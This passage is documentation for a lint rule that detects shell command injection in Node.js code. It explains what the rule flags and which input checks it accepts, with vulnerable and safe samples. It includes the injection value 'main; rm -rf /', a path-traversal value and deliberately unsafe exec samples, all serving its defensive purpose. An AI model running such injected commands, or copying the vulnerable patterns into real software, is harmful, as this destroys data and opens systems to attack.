# `noctcore-security/no-shell-interpolation`

> A dynamically-built command string must not flow into a shell runner. Pass the program and its arguments separately.

<!-- begin generated rule header -->
🔘 Opt-in: not in `recommended` · 💭 Type information: not needed
<!-- end generated rule header -->

`recommended` does not turn this rule on, so shell commands are not checked until you do. The rule
often cannot see where a value comes from, and on real projects close to half of the reports with a clear
answer were on commands that were safe, such as test helpers and commands built from fixed names.

Turn it on for code that starts programs with values from users, files or the network, such as a
server, a worker, or a command line tool that reads other people's files:

```js
'noctcore-security/no-shell-interpolation': 'error',
```

## Why

A dynamically-interpolated command string handed to a shell is the classic command-injection sink:

```ts bad
// a crafted `branch` runs arbitrary commands
exec(`git checkout ${branch}`);
```

If `branch` is `main; rm -rf /`, the shell happily runs both. The fix is to pass the program and its
arguments separately, so the OS never re-parses a shell string:

```ts good
// no shell: arguments cannot inject
execFile('git', ['checkout', branch]);
```

## What it flags

Precision is the whole point — this rule fires **only** on the genuinely dangerous shape:

- **`exec` / `execSync`** (always run a shell): a first argument that is a template literal with
  expressions, or a `+` concatenation with a dynamic part, written at the call or held in a binding
  the call names (see [Where the command is read](#where-the-command-is-read)).
- **`spawn` / `spawnSync` / `execFile` / `execFileSync`**: the same dynamic first argument, but **only**
  when an options object literal passes a `shell` value other than `false`: `true`, a shell path
  string, or any value decided at run time. With a shell, Node joins the program and the args
  array with spaces into the command string, so a dynamic element of the args array is checked the
  same way, read where it lands (`spawn('sudo', [tool], { shell: true })` runs `tool` as a
  program). An args value that is not an inline array (a binding, a call, a spread) is reported.
- **A shell as the program**, with no `shell` option (or a statically off one): `sh`, `bash`, `zsh`,
  `dash`, `ksh`, `mksh`, `ash` or `fish` (by basename, `/bin/sh` too, also started through `env`
  as in `spawn('/usr/bin/env', ['sh', '-c', cmd])`) told to run a command with `-c` (also in a
  cluster such as `-lc`, after other options such as `-e`, `-o pipefail` or `--rcfile file`),
  `cmd` / `cmd.exe` with `/c` or `/k`, and `powershell` / `pwsh` with `-Command` (cut short down
  to `-c`, with `-` or `/`, in any case) or `-CommandWithArgs` / `-cwa`. A Windows program is
  also matched by the last part of a backslash path (`C:\Windows\System32\cmd.exe`). The args
  may be an inline array or a binding that holds one (`const args = ['-c', cmd]`), also under a
  fixed key of an object (`holder.args`), and each branch of a `?:`, `||`, `&&` or `??` is a list
  of its own (`const args = fast ? ['-c', a] : ['-c', b]`). Under two or more keys (`h.o.args`)
  the list is read from the literals alone: each object on the way must be an object literal,
  written in place or held in a `const` whose only uses are its declaration and this read, and
  each key must be written once in its literal as a plain property. Any other use of such an
  object (a write under it, an alias, a call that gets it), a spread, a computed key, a getter, a
  setter, a method or a second property of the same name beside the key makes the list unknown,
  and the call is reported. So does a key on the way that is not a fixed name (`h[k].args`,
  `h[1].args`) when the binding holds an object literal. A spread of such an
  array is read in place (`spawn('sh', [...args])`). A spread the rule cannot read may hold
  options, so the words after it are still read (`[...flags, '-c', cmd]`); when the command of a
  POSIX shell would be the first value of such a spread (`['-c', ...rest]`) nothing is read. A
  binding that may change before the call (`args[1] = x`,
  `args.push(x)`, a write through an alias, another write of a `let` that is not all fixed words,
  or handed to a call other than a runner) is reported: the command is then whatever was put
  there. Uses that cannot change the array keep its command known: `.length`, an index read,
  `includes`, `indexOf`, `lastIndexOf`, `join`, `at`, `console.*` (unless the file may change
  what a `console` method does: it uses `console` in any other way, such as `console.log = f`;
  names it through another object, as a key such as `const { console: c } = globalThis`, or in a
  string or template other than one a `console` call just prints, such as
  `Reflect.set(globalThis, 'console', f)` or `require('node:console')`; or can reach it without
  naming it, so that a name built from split text would do, as in
  `globalThis['con' + 'sole']`: the file names `globalThis`, `global`, `window`, `self`, `eval`,
  `Function` or `createRequire`, reads the `constructor` member of any value (`value.constructor`,
  `const { constructor: C } = value`, the string `'constructor'` anywhere but as a key an object
  literal or a class declares), uses `this` outside every function or in a plain function, uses
  `module` for anything but `module.exports`, or loads a module whose name is not a string
  literal with `require(name)` or `import(name)`), `JSON.stringify` with no replacer, a plain template (not a tagged one, whose tag gets
  the array), `+` or `String(args)` use, and a spread into a new array literal. Fixed
  text added with `push` is read after the elements; fixed text added with `unshift` or `splice`
  keeps the command known only when every element is fixed text too. The element the shell runs is checked like an `exec` command when it is built from
  runtime parts here or in the `const` it names, also after it moves through a holder
  (`holder.value`), an element (`items[0]`), destructuring, a local function that returns its
  parameter or a callback (`[cmd].forEach((c) => ...)`); for `cmd.exe` and PowerShell the
  elements after it are more of the same line, so a runtime one there is checked too, a spread
  included (`['/c', npm, ...args]`). After `-CommandWithArgs` only the first word is the command.
  The words after a POSIX shell's command are its `$0`, `$1` ..., which it does not re-parse.

```ts bad
// shell:true re-parses the interpolated command
spawn(`cmd ${x}`, { shell: true });
// and the args array, joined into it
spawn('ls', [req.query.dir], { shell: true });
```

A shell chosen at run time is a shell on some machine. This call is an injection sink on Windows
only, which is exactly where a macOS developer never sees it fail:

```ts bad
spawn(`git ${branch}`, { shell: process.platform === 'win32' });
```

```ts bad
// no shell option, but the program is a shell running a built command
spawn('sh', ['-c', `dig +short ${domain} A`]);
```

### Where the command is read

The command of every runner above (`exec`, a `shell` option, a shell as the program, a local
runner) is read the same way. Its text may be written at the call or reach it:

- along an exact move: a `const`, a holder (`holder.value`), an element (`items[0]`),
  destructuring, a local function that returns its parameter, a callback
  (`[cmd].forEach((c) => exec(c))`), or the parameter of a callback handed to `.then` on
  `Promise.resolve(cmd)`. That last move is exact, also for an `async` callback, only when nothing
  else can call the callback or give its parameter another value: the callback is an arrow or a
  function expression without a name, written in place as the only argument of `.then`, not a
  generator, with exactly that one plain parameter, which it never writes, and (unless it is an
  arrow) no mention of `arguments`; and the file leaves the global `Promise` as it is (every use
  of the name calls a member by a fixed name, as in `Promise.all(list)`, is `new Promise(...)` or
  is a type; no string mentions it; the file names no way to a prototype, so no `prototype`,
  `__proto__`, `getPrototypeOf` or `setPrototypeOf`; it reads no member by a key computed at run
  time (`value[k]`, `value['__pro' + 'to__']`, `const { [k]: p } = value`), since such a key can
  spell any of these, and never names `Reflect`; and it cannot reach globals some other way, as
  described for `console` above). A `.then` callback that fails one of these is a looser move. Its runtime parts can be
  proven (see below) where the call is, or where the text was built when nothing is read after the command
  (no joined args array, no rest of a `cmd.exe` line): a string does not change after it is built,
  so `const cmd = ...` built after a check stays checked inside a later callback;
- along a looser move (a `let` written once in a branch, a holder the rule cannot show to be
  unchanged): the call is reported unless the value it reads is itself proven;
- in each branch of a `?:`, `||`, `&&` or `??` (`exec(isWin ? winCmd : cmd)`);
- in each value given to a `let`, a `var` or a parameter that is written more than once
  (`let cmd = 'git log'; if (author) cmd += ` --author=${author}`;`). Every value written
  anywhere is read at every call that runs the binding, whatever the order, with one exception:
  a write that can only run after the call has read the binding is not counted. That is a write
  later in the text to a `let`, a `const` or a parameter (not a `var`) that only the function
  declaring it uses, so no closure reads or writes it, with no loop around both the read and the
  write (`let cmd = 'ps'; exec(cmd); cmd = `cat ${file}`;` reports nothing for the first call).
  A binding a callback also uses, or a write in the same loop, is read at every call. A runtime part there
  must be proven where it is written, not at the call: the binding may be written again before
  the call runs, in a loop for one. Text added with `+=`, or built from the binding itself
  (`cmd = `${cmd} ${x}``), follows text the rule does not know at that point, so a value in it is
  proven only by a literal allowlist or a constant. A `let` that keeps its first value is read
  like a `const`.

Past eight branches or bindings a value is not followed further: unless every branch left is
written as fixed text, it is read as it stands, which reports unless the value is proven itself.
The same goes for a `const` that would take the command past 5,000 runtime parts (the text between
them does not count), or past about 32,000 characters of text read from several constants, as
templates that repeat each other many times do. The name of the program (`spawn(shell, ['-c', cmd])`)
and the options before the command are known at any length.

A command the rule cannot read as built text is not reported on any shell runner (`exec(cmd)`,
`spawn(cmd, { shell: true })`, `spawn('sh', ['-c', cmd])`): a parameter, an unknown binding, the
result of a call, a property written piece by piece (`opts.cmd += x`), or a sequence expression.
The rule targets commands built from runtime parts rather than flagging every opaque string passed
to a shell runner, so helper-built static commands and local wrapper bodies do not false-positive.

```ts bad
function leases(file: string) {
  const cmd = `cat ${file} 2> /dev/null | grep iface`;
  return execSync(cmd);
}
```

```ts bad
function log(author: string) {
  let cmd = 'git log --oneline';
  if (author) cmd += ` --author=${author}`;
  return execSync(cmd);
}
```

### Local runners

A function in the file that hands its parameter to a shell is a runner itself, and a call to it
is checked like `exec`: a function declaration that is never reassigned, or a `const` bound to an
arrow or a function expression, with a plain parameter that is never written and is the whole
command of a runner call in its body (`(cmd) => exec(cmd)`, also inside a nested function such as
a `new Promise` callback, and through an exact move such as `const c = cmd; exec(c)`) or a word
of it that runs as a program
(`` exec(`powershell.exe -Command "${cmd}"`) ``, `` exec(`${tool} --version`) ``). A parameter
the function proves as a program name before the call (a literal allowlist) is not one. The
runner call in the body is reported as well, unless every caller passes fixed text (see
[Helpers called only with fixed text](#helpers-called-only-with-fixed-text)); so is each call
that passes text built from runtime parts.

```ts bad
import { exec } from 'node:child_process';
import { promisify } from 'node:util';

const execAsync = promisify(exec);
const runWinCmd = (cmd: string) => execAsync(`powershell.exe -Command "${cmd}"`);

export function remove(dir: string) {
  return runWinCmd(`Remove-Item '${dir}' -Force -Recurse`);
}
```

```ts good
function sh(cmd: string) {
  return execSync(cmd, { encoding: 'utf8' });
}

export function tag(ref: string) {
  if (!/^[a-z0-9][a-z0-9._-]*$/i.test(ref)) throw new Error('bad ref');
  return sh(`git describe --tags ${ref}`);
}
```

Only one level is followed: a helper that calls another helper is not a runner, and neither is a
method (`this.run(cmd)`) or a function kept in an object. Naming such a helper in `extraCallees`
has its calls checked too, by their first argument. For a helper imported from another file, see
[Runners in another module](#runners-in-another-module).

### Runners in another module

The rule reads only the file being linted. A helper imported from another module that hands its
argument to a shell is not seen, and its callers are silent by default. In
[GHSA-3f7j-7jwc-fxfj](https://github.com/advisories/GHSA-3f7j-7jwc-fxfj) (`systeminformation`),
service names went into a PowerShell command passed to `util.powerShell`, which is defined in
another file. `extraCallees: ['powerShell']` has such calls checked:

```ts bad options={"extraCallees":["powerShell"]}
import * as util from './util';

export function services(names: string[]) {
  let command = 'Get-Service -Name Spooler';
  names.forEach((name) => {
    command += `,${name}`;
  });
  return util.powerShell(command);
}
```

Text appended to a binding is proven by a literal allowlist:

```ts good options={"extraCallees":["powerShell"]}
import * as util from './util';

const SERVICES = ['Spooler', 'W32Time'];

export function services(names: string[]) {
  let command = 'Get-Service -Name Spooler';
  names.forEach((name) => {
    if (!SERVICES.includes(name)) return;
    command += `,${name}`;
  });
  return util.powerShell(command);
}
```

When the names are not known up front, check each one and run one command for it:

```ts good options={"extraCallees":["powerShell"]}
import * as util from './util';

export function services(names: string[]) {
  return names.map((name) => {
    if (!/^[a-z0-9][a-z0-9._-]*$/i.test(name)) throw new Error('bad service name');
    return util.powerShell(`Get-Service -Name ${name}`);
  });
}
```

Removing characters is not read as a check. The upstream fix,
`name.replace(/[^a-zA-Z0-9 _.\-@]/g, '')` on text that is appended to the command, still reports with
the option, and so does a template that holds text cut with `slice`. Check each value against an
anchored pattern before a single template, or against a literal allowlist when text is appended in
a loop.

A name in `extraCallees` matches:

- the name as called (`powerShell(...)`);
- a member of any object (`util.powerShell`, `this.util.powerShell`, `util?.powerShell`);
- the module's own name behind a renamed import or require (`import { powerShell as ps }`,
  `const { powerShell: ps } = require('./util')`).

For a default import, list the local name. Matching is by name only, so prefer a specific name:
`run` also matches `db.run(...)`.

The first argument of a configured name is read, and it must be the command string itself. These
call results are read: `join` with a quoted separator on an array written in place with no spread
(`['gci', name].join(' ')`), `concat` on a string written in place (a literal, a template or a `+`
with one), `String()` around built text, and a local function that returns its argument. The result
of most other calls, such as `util.powerShell(command.slice(0, -1))`, is not.

A helper declared in the linted file is also read at each parameter it hands to the shell, or
passes on as the command of a call that matches a configured name. With `run` listed, a helper that
passes its parameter to `db.run` counts, whether or not `db` is a shell.

These are not covered:

- an imported helper that takes the command in another position, or inside an object or an array;
- an array or a string held in a binding and then joined or concatenated, such as parts collected
  with `push` (`util.powerShell(parts.join(' '))`), and a `join` with no separator or on an array
  with a spread;
- a second name given in the file (`const ps = util.powerShell`,
  `const { powerShell: ps } = util`, `promisify(util.powerShell)`);
- a computed key (`util['powerShell']`), a cast or `!` around the callee, and `.call` and `.apply`;
- a member called `exec` on an object that is not `child_process`, which is read as
  `RegExp.prototype.exec`. Import such a wrapper by name, or rename it.

### Promisified runners

A binding made with `promisify` from a `child_process` runner is followed through scope and checked
like the runner it wraps (`util.promisify(cp.exec)` and
`promisify(require('child_process').exec)` too):

```ts bad
import { exec } from 'node:child_process';
import { promisify } from 'node:util';

const execAsync = promisify(exec);

export async function checkout(branch: string) {
  await execAsync(`git checkout ${branch}`);
}
```

```ts good
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';

const execFileAsync = promisify(execFile);

export async function checkout(branch: string) {
  await execFileAsync('git', ['checkout', branch]);
}
```

There is **no autofix**: the safe rewrite changes the call shape (string → program + args array).

## What it does not flag

The array-args, no-shell forms are safe and left alone, even with a dynamic argument (and with a
statically off `shell`: `false`, `null`, `undefined` or `''`):

```ts good
// left alone: no shell
spawn('ls', [dir]);
execFile('git', ['log', branch]);
```

`exec` called as a **member on a non-`child_process` object** — notably `regex.exec(...)` — is
excluded so `RegExp.prototype.exec` never false-positives. The `child_process` member form is
recognised via the conventional object names `cp` / `childProcess` / `child_process`, a member of
`require('child_process')` itself (`require('node:child_process').exec(cmd)`), or the bare
imported `exec(...)`.

An options object passed by name (`spawn(cmd, options)`) is not followed, so its `shell` value is
not seen. A runner wrapped some other way than `promisify` (a hand-written `new Promise` around
`exec`) is not followed either; name the wrapper in `extraCallees`. A wrapper imported from another
file is not seen either unless it is named there (see
[Runners in another module](#runners-in-another-module)).

A fully static command is not flagged either: `exec('ls -la')`, a template literal with no
expressions, or a `+` of literals only (`'ls ' + '-la'`). Neither is a part that is an in-file
`const` literal (`const BIN = '/usr/bin/git'`), or a `path.join(...)` whose every argument is such
fixed text: it is read as the text it gives, once as POSIX joins it and once as Windows does
(`path.join('/usr/bin', 'sudo')` is `sudo`, a wrapper). `path` must be the `path` or `node:path`
module, bound by an import or a `require` and used only to read its members (or `join` imported by
name); `path.posix.join`, `path.resolve`, a spread or a runtime argument are runtime values.
`exec(await 'ls')` and `exec(await Promise.resolve('ls'))` are that same literal, unless the file
can add `then` to a prototype. A file can when it names `prototype`, `__proto__`, `defineProperty`,
`defineProperties`, `setPrototypeOf` or `getPrototypeOf`, or reads a member by a name it does not
spell. The await is then not the literal, and the command is reported.

`quote([a, b])` from the `shell-quote` package (bound by an import or a `require`, with an inline
array and no spread) is read as its words with a space between them, as if they were not quoted.
The quoting itself is not a proof: it leaves a leading `-` alone (`quote(['-o/srv/app.js'])` is
still an option) and `cmd.exe` does not read it. A word whose parts are proven without the quoting
stays proven with it:

```ts bad
import { quote } from 'shell-quote';

// the quoting does not stop `url` from being an option
exec(`curl -sS ${quote([url])}`);
```

```ts good
import { quote } from 'shell-quote';

function sync(target: string) {
  if (!/^[a-z0-9][a-z0-9_-]*$/.test(target)) throw new Error('bad target');
  exec(`rsync -az /srv/public/ ${quote([`deploy@mirror.example.com:${target}`])}`);
}
```

A number is not treated as checked: `Number(x)` can be negative, and a leading `-` is an option
(`head ${Number(n)}` with `n = '-5'`). Check the text you interpolate.

### Helpers called only with fixed text

A parameter of a helper is fixed text when nothing but this file can call the helper and every
call passes fixed text for that parameter. The command is then read once with each text
(`has('sudo')` still makes the next word a program).

```ts bad
import { execSync } from 'node:child_process';

// exported: another module may pass anything
export function has(tool: string) {
  execSync(`${tool} --version`);
}
has('docker');
```

```ts good
import { execSync } from 'node:child_process';

function has(tool: string) {
  execSync(`${tool} --version`);
}
has('docker');
has('docker-compose');
```

All of this must hold, or the command in the helper is reported:

- the helper is a function declaration, or a `const` that holds an arrow or an unnamed function
  expression, at the top of the file or of a function body, and is never reassigned;
- it is not exported, and not declared at the top level of a classic script, where another script
  can call it. A CommonJS file must be configured as `sourceType: 'commonjs'`;
- every use of its name is a direct call. `module.exports = { has }`, `names.forEach(has)`,
  `const check = has`, `has.call(...)` or `typeof has` in a type ends the reading, and so does an
  `eval` in the file;
- the parameter is a plain name without a default, never written, in a function that uses neither
  `arguments` nor a `this` parameter;
- every call passes, with no spread up to that position, a string literal, an in-file `const`
  string or a `+` or template of these, at most 256 characters long and at most 64 different
  texts; or a name that the statement right before the call sets to such text, when the call is a
  statement of its own (`path = '/usr/bin/chromium'; await install(path);`);
- the command has at most 64 readings: the texts are multiplied over every use, so a parameter that
  the command uses twice may hold 8 texts.

Only direct callers are read: a helper that passes its own parameter on to a second helper keeps
the report in the second one.

### Values the function already checked

A runtime part is left alone when the function gave up on any other value before the call: an
`if` whose branch ends in `return`, `throw`, `break` or `continue`, earlier in an enclosing block,
or an `if (check) { ... }` around the call, in the same function as the call: a check outside a
callback, or above a hoisted function declaration, does not count inside it. The check must be one
the rule can read:

- an allowlist of literals: `includes` on an array literal, `has` on a `new Set([...])` (inline or
  in a `const`), `indexOf(x) === -1` / `!== -1`, `===` / `!==` against literals or in-file `const`
  strings, or `==` / `!=` against a string literal. A list in a `const` counts only if it never
  changes: it is wrapped in `Object.freeze([...])`, or it is not exported, not declared at the top
  level of a classic script (another script can change it there), and every use of it is an
  `includes` / `indexOf` / `has` call (or `new Set(list)`), so no `push`, `add` or `list[0] = x`
  anywhere;
- `test` with a regex (inline or in a `const`) anchored at both ends, without the `m` flag, whose
  every character is shell-inert: no `.`, no `\s`, no negated class, none of
  ``;&|$`()<>{}[]*?!~%'"\^``, and no whitespace or line break (a space splits the value into
  several arguments). `%` is there for Windows, where Node runs the command through `cmd.exe`,
  which expands `%VAR%` anywhere in a word. A regex that admits `-`, `+` or `#` must pin the first
  character to something else (`^[a-z][a-z0-9-]*$`): a leading `-` turns the value into an option
  (argument injection, CWE-88), so does a leading `+` for some tools (`dig +short`, `set +x`), and
  a leading `#` comments out the rest. A value glued to text before it in the same word
  (`` `git log --author=${author}` ``) cannot start an option, so there `-`, `+` and `#` may lead.
  Text ending in `-` or `+` does not count as inside a word: `` `tool -${x}` `` with
  `x = '-output=f'` is a long option. The regex must not accept the empty string (`^[a-z]*$`,
  `^([a-z]+)?$`): an empty value drops out of the command, so `` `rm -rf /srv/${x}` `` removes
  `/srv/` and an empty argument shifts the ones after it. A regex in a `const` counts only if it
  is not exported, not declared at the top level of a classic script, and every use of it is a
  `test` / `exec` call or an argument of `pattern`,
  `regex`, `match` and the like, so no `RE.test = ...` or `RE.compile(...)`;
- a schema with such a pattern or a literal set: `const { error, value } = schema.validate(x)`
  followed by an exiting `if (error)`, `schema.parse(x)` (which throws), or `result.data` of
  `const result = schema.safeParse(x)` after an exiting `if (!result.success)`; a field of a parsed
  object schema counts when that field's schema does (`Body.parse(body).mode`,
  `const { mode } = Body.parse(body)` with `z.object({ mode: z.enum([...]) })`), as long as nothing
  changes the parsed object or the result (every use of `parsed` reads a field and every use of
  `result` reads `success`, `error` or `data`, so no `parsed.mode = other`, `result.data = other`
  or `Object.assign(parsed, other)`, before or after the check) and no spread, computed key or
  later key of the same name follows the field in the shape. The schema is an in-file chain that
  starts at the zod or joi import (`import { z } from 'zod'`, `import Joi from 'joi'`,
  `require('joi')`), possibly through `const` chains read under the same rules, with `.pattern(re)`
  / `.regex(re)` (no options argument; a string name or message is fine) or `.valid(...)` /
  `.enum([...])` / `.literal(...)`, and every other method in the chain only narrows (`min`, `max`,
  `length`, `required`, `optional`, `trim`, `lowercase` and the like). A literal in a chain that
  changes case is read as written and as each case it can be mapped to (`.valid('SUDO').lowercase()`
  may hold `sudo`, a wrapper). A chain with `default`,
  `catch`, `failover`, `pipe`, `transform`, `allow` or any other method
  can let another value through and is not read. Every `const` in the chain must stay unchanged:
  not exported, not declared at the top level of a classic script, and every use a type position
  (`z.infer<typeof S>`), a direct `parse` /
  `safeParse` / `validate` call (or their async forms), a chain step (`S.min(1)`) or an argument
  of a schema builder (`z.object({ mode: S })`, `z.array(S)`) whose result is itself used only
  these ways, or the initializer of a binding that follows the same rules. Anything else cancels
  it: `S.parse = (v) => v`, `S._def.checks.pop()`, `const d = S._def`, `Object.assign(S, x)`, a
  helper call such as `patch(S)`, or a change through a schema that holds it
  (`const B = z.object({ m: S }); B.shape.m.parse = ...`). The zod or joi root may only be used
  through calls (`z.string()`, `z.coerce.number()`) and in types, so `extendZod(z)` or
  `z.ZodString.prototype.parse = ...` cancels every schema in the file.

- a field of a NestJS request DTO that `class-validator` restricts to literals: `dto.field`, or
  `field` from `const { field } = dto`, where the DTO class is declared in the file (no
  superclass, no decorator, declared before the controller, named nowhere else but in types) and declares the field once with `@IsIn([...])` holding only
  string literals and no options, next to nothing but `@IsString()`, `@IsNotEmpty()` or
  `@IsDefined()` without arguments (`@ValidateIf`, `@IsOptional`, `each` and `groups` let other
  values through). The parameter must be a plain one that is never written and whose every use
  reads a field by a fixed name or is destructured by a `const`; its type must be that class; its
  only decorator must be `@Body`, `@Query` or `@Param` whose arguments are all
  `new ValidationPipe(...)`; every `@UsePipes` on the method and the class must hold only
  `ValidationPipe` or `new ValidationPipe(...)` too, with at least one pipe in place; and each
  pipe must have no options or only literal `whitelist`, `forbidNonWhitelisted`, `transform`,
  `disableErrorMessages`, `errorHttpStatusCode`, `stopAtFirstError`, `dismissDefaultMessages` or
  `enableDebugMessages` (`groups`, `skipMissingProperties`, `expectedType` and any other option
  cancel it). The method must have exactly one route decorator (`@Get`, `@Post` ...) and
  otherwise only `@HttpCode`, `@Header`, `@Version`, `@UseGuards` or `@UsePipes`, in a class
  declaration with one `@Controller` and otherwise only `@UseGuards` or `@UsePipes`: any other
  decorator (`@OnEvent`, `@Cron`) may have the method called without the pipes. Nothing else in
  the file may name the method, read a member by a runtime name on any object (`c[k]`,
  `const { [k]: f } = c`, any use of `Reflect`, `eval`, `Function` or a name of the global object
  such as `globalThis`, and `Object` other than calling `Object.keys`, `freeze`, `isFrozen`, `is`,
  `hasOwn` or `fromEntries` on the global itself, so `Object.values(c)` and `const O = Object`
  count),
  use `this` other than to read a member by a fixed name, or use the controller class other than
  in the `controllers: [...]` of a `@Module({...})` decorator from `@nestjs/common` (no `new`, `extends`, type or alias), and the handler must
  not mention `arguments`, so only the framework calls it. Without `transform` the pipe hands the
  handler the request's own object, so every other parameter of the handler must take one named
  value of the request by a key that is not empty (`@Param('id')`, `@Query('page')`, `@Body('note')`, `@Headers('x')`);
  `@Req()` or a second `@Body()` would be another name for the checked object and keeps the
  report. Every decorator and `ValidationPipe`
  must be bound by an import of `class-validator` or `@nestjs/common` (a namespace import counts
  when it is only used to read its members). The field is then read as each literal it can hold,
  like a value checked against a list.

```ts good
import { Body, Controller, Post, ValidationPipe } from '@nestjs/common';
import { IsIn } from 'class-validator';

class DigDto {
  @IsIn(['acme.example.com', 'api.example.com'])
  domain!: string;
}

@Controller('dns')
export class DnsController {
  @Post('dig')
  dig(@Body(new ValidationPipe()) dto: DigDto) {
    return spawnSync('sh', ['-c', `dig +short ${dto.domain} A`]);
  }
}
```

A value in a word that runs as a program is proven only by a literal allowlist, a literal
`enum` / `valid` schema or a constant. No regex or schema pattern proves it: `^[a-z]+$` admits
`reboot` and `sh`. A word runs as a program when it is:

- the first word of a command: first in the string, or after `;`, `&`, `|`, `(`, `)`, a backtick or
  a line break, after `NAME=value` (whatever the value, `NODE_ENV=${mode}` included, and also when
  a value forms the name, `${name}=x`), after bash's `NAME+=value` and `NAME[i]=value` (an
  assignment is one word through spaces in its brackets or quotes: `A[ 0 ]=x`, `A["x y"]=1`,
  `A="x y"`), after a redirect (`>out`, `2>/dev/null`, `< in`), or after a reserved word (`!`, `{`, `if`, `then`,
  `else`, `elif`, `do`, `while`, `until`); a value glued to a path there (`/usr/bin/${tool}`,
  `./${tool}`) counts too;
- any word after a wrapper, up to the next separator, options included (`sudo -u deploy ${tool}`,
  `timeout 30 ${tool}`, `sh -c '${cmd}'`). The wrappers are `sudo`, `doas`, `su`, `runuser`,
  `env`, `nice`, `ionice`, `nohup`, `setsid`, `timeout`, `stdbuf`, `taskset`, `flock`, `time`,
  `watch`, `xargs`, `strace`, `ltrace`, `chroot`, `nsenter`, `unshare`, `exec`, `command`,
  `builtin`, `eval`, `source`, `.`, `coproc`, `ssh` (everything after the host runs remotely),
  the shells `sh`, `bash`, `zsh`, `dash`, `ksh`, `fish` and `busybox`, `powershell` and `pwsh`
  (in any case, with or without `.exe`), `cmd` once it is given `/c` or `/k`
  (`cmd.exe /d /c ${x}`), and the package runners
  `npx`, `bunx`, `uvx`, `pipx`, `npm exec`, `pnpm dlx` / `exec`, `yarn dlx` / `exec` and
  `bun x`, plus `find ... -exec` / `-execdir` / `-ok` / `-okdir`. They match by basename and with
  quotes stripped (`/usr/bin/env`, `'sudo'`). A word built from a proven value counts when it can
  spell one: after `find`, a word that starts with a written `-` (`find . -${x}`, `x = 'exec'`), and
  after a package runner, a word in the subcommand position (`npm ${x} ${t}`, also after options and
  their values, `npm --prefix /srv ${x}`). A value that starts a word cannot start with `-`, so
  `find . ${x}` is not an action, and `npm install ${x}` already has its subcommand. A program word that holds a shell parameter
  (`$SHELL`, `"$SHELL"`, `${SUDO:-sudo}`, bash's `$'env'`) counts as a wrapper too: it can name any program.

An in-file `const` bound to a string (`const P = 'sudo'`, `const SEP = ';'`) is read as its text,
through wrappers that keep it (`String(';')`, `';' as string`, `';' satisfies string`).
So is a value checked against literals: the command is read once with each text it can hold, and
every reading must hold. After `if (e !== '=') return`, `` `A${e}1 ${t}` `` is an assignment and
`t` runs as the program; after `['sudo', 'ls'].includes(p)`, `` `${p} ${t}` `` may be `sudo ${t}`.
This is a list: a command not on it that runs its arguments is not seen. Bash's `&>file` is read
as `&` and then a redirect, the way `/bin/sh` reads it where it is dash (Debian, Ubuntu): there
`` `ls &>/dev/null ${x}` `` runs `x` as a program. `2>&1` and `>&2` stay redirects, but an escaped
`>` before `&` does not make one (`` `echo \>&${x}` `` runs `echo` in the background, then `x`). Quotes do not
hide separators here, so `` `echo "a; ${x}"` `` reads `x` as a program, which only reports more.

```ts bad
function run(tool: string, file: string) {
  if (!/^[a-z]+$/.test(tool) || !/^[a-z]+$/.test(file)) return;
  exec(`${tool} ${file}`);
}
```

```ts good
const TOOLS = ['git', 'ls'];
function run(tool: string, file: string) {
  if (!TOOLS.includes(tool) || !/^[a-z]+$/.test(file)) return;
  exec(`${tool} ${file}`);
}
```

Every write to the checked binding must come before the check, in the function that declares it:
a write from a nested function (`const reset = () => { x = other; }`) cancels the check, since it
can run at any time. A binding declared outside the checking function (a closure over an outer
`let`) must never be written after its `let` or `const` declaration, since the checking function
can run between the outer writes (hoisted above them, or resumed after an `await`). A change made
through an alias (`const p = parts; p.push(y)`), `Object.assign` or `Reflect.set` counts as a
write, and so does a list or `Set` changed through another `const` name for it. A count written as
`{00}` allows zero repetitions like `{0}`. A value glued right after a `/`
(`` `rm -rf /srv/${x}` ``, also through quotes, `` `rm -rf /srv/"${x}"` ``) is a path segment, so
its regex must refuse `.`, `..`, `/` and the empty string, and may admit `/` only when it admits no
`.` and cannot start with `/` (`^[a-z]+(\/[a-z]+)*$`): `^[a-z./]+[a-z]$` lets `../../etc` climb out
of `/srv`. A value glued right after another value (`/srv/${a}${b}`) must hold both as a path
segment and as the start of a word. A direct `eval(s)` (also behind a type-only wrapper such as `eval!(s)` or
`(eval as any)(s)`) in the function after the check, or in any function nested in the one that
declares the binding, counts as a write. A global with no declaration in the file (one the config
declares writable), and a `let`, `var` or function declared at the top level of a classic
script, is never treated as checked: another script can reassign it, across an `await` for
instance. A file counts as a classic script when its configured source type is `script`, even when it is plainly CommonJS (`module.exports = h`): its top-level bindings are then not trusted, and checks on them are reported. So does a legacy `.eslintrc` setup, where ESLint assumes `script` unless `sourceType` is set. Configure such files as `sourceType: 'commonjs'` (or `'module'`). The rule follows `const` aliases (`const picked = sort`) and the global `String(x)`.
The check may be made on a value that holds the checked binding through exact moves (a `const`
alias, a local function that returns its parameter unchanged, an entry of a `const` object or array
literal that is only read, the one element an inline callback receives), when no binding on the way
is assigned after its declaration and the checked binding is not a `var`. The result of the check
may pass through such a function inside the test (`if (!forward(ok)) return;`) or reach the call
inside a callback run where it is passed (`[ok].forEach((relay) => { if (!relay) return; ... })`,
one parameter, not `async`), for a checked binding that is never written or changed after its
declaration.

```ts bad
// the check does not stop the call: it only logs
function list(sort: string) {
  if (!['asc', 'desc'].includes(sort)) log('unknown sort');
  exec(`ls --sort ${sort}`);
}
```

```ts good
// only `asc` or `desc` reach the shell
function list(sort: string) {
  if (!['asc', 'desc'].includes(sort)) return;
  exec(`ls --sort ${sort}`);
}
```

```ts good
// an anchored, shell-inert pattern
function list(name: string) {
  if (!/^[a-z0-9_][a-z0-9_-]*$/.test(name)) throw new Error('bad name');
  exec(`ls ${name}`);
}
```

`.replace()` or `.replaceAll()` written in the command keeps a regex check on the value when its
search text is a string literal that holds a character no accepted regex admits, such as a quote
or a space: the call then finds nothing and changes nothing. This is the usual quote doubling for
PowerShell. After an allowlist of literals, with a regex or a variable as the search text, or when
the result is put in a variable first, the value counts as unchecked.

A value that fills the single quotes after a parameter of a PowerShell cmdlet cannot be read as an
option, so its regex may admit a leading `-` there. It must not admit a typographic single quote
(U+2018, U+2019, U+201A or U+201B), which PowerShell also reads as the end of the text. A regex that
admits one is reported there even when it refuses a leading `-`:

```ts good
import { execFile } from 'node:child_process';

export function status(name: string) {
  if (!/^[A-Za-z0-9._-]+$/.test(name)) throw new Error('bad name');
  execFile('powershell', ['-Command', `Get-Service -Name '${name.replaceAll("'", "''")}'`]);
}
```

This is read only in the `-Command` argument of `powershell` or `pwsh` started without a shell: a
shell in between would remove the single quotes. The call must show that. The function it calls is
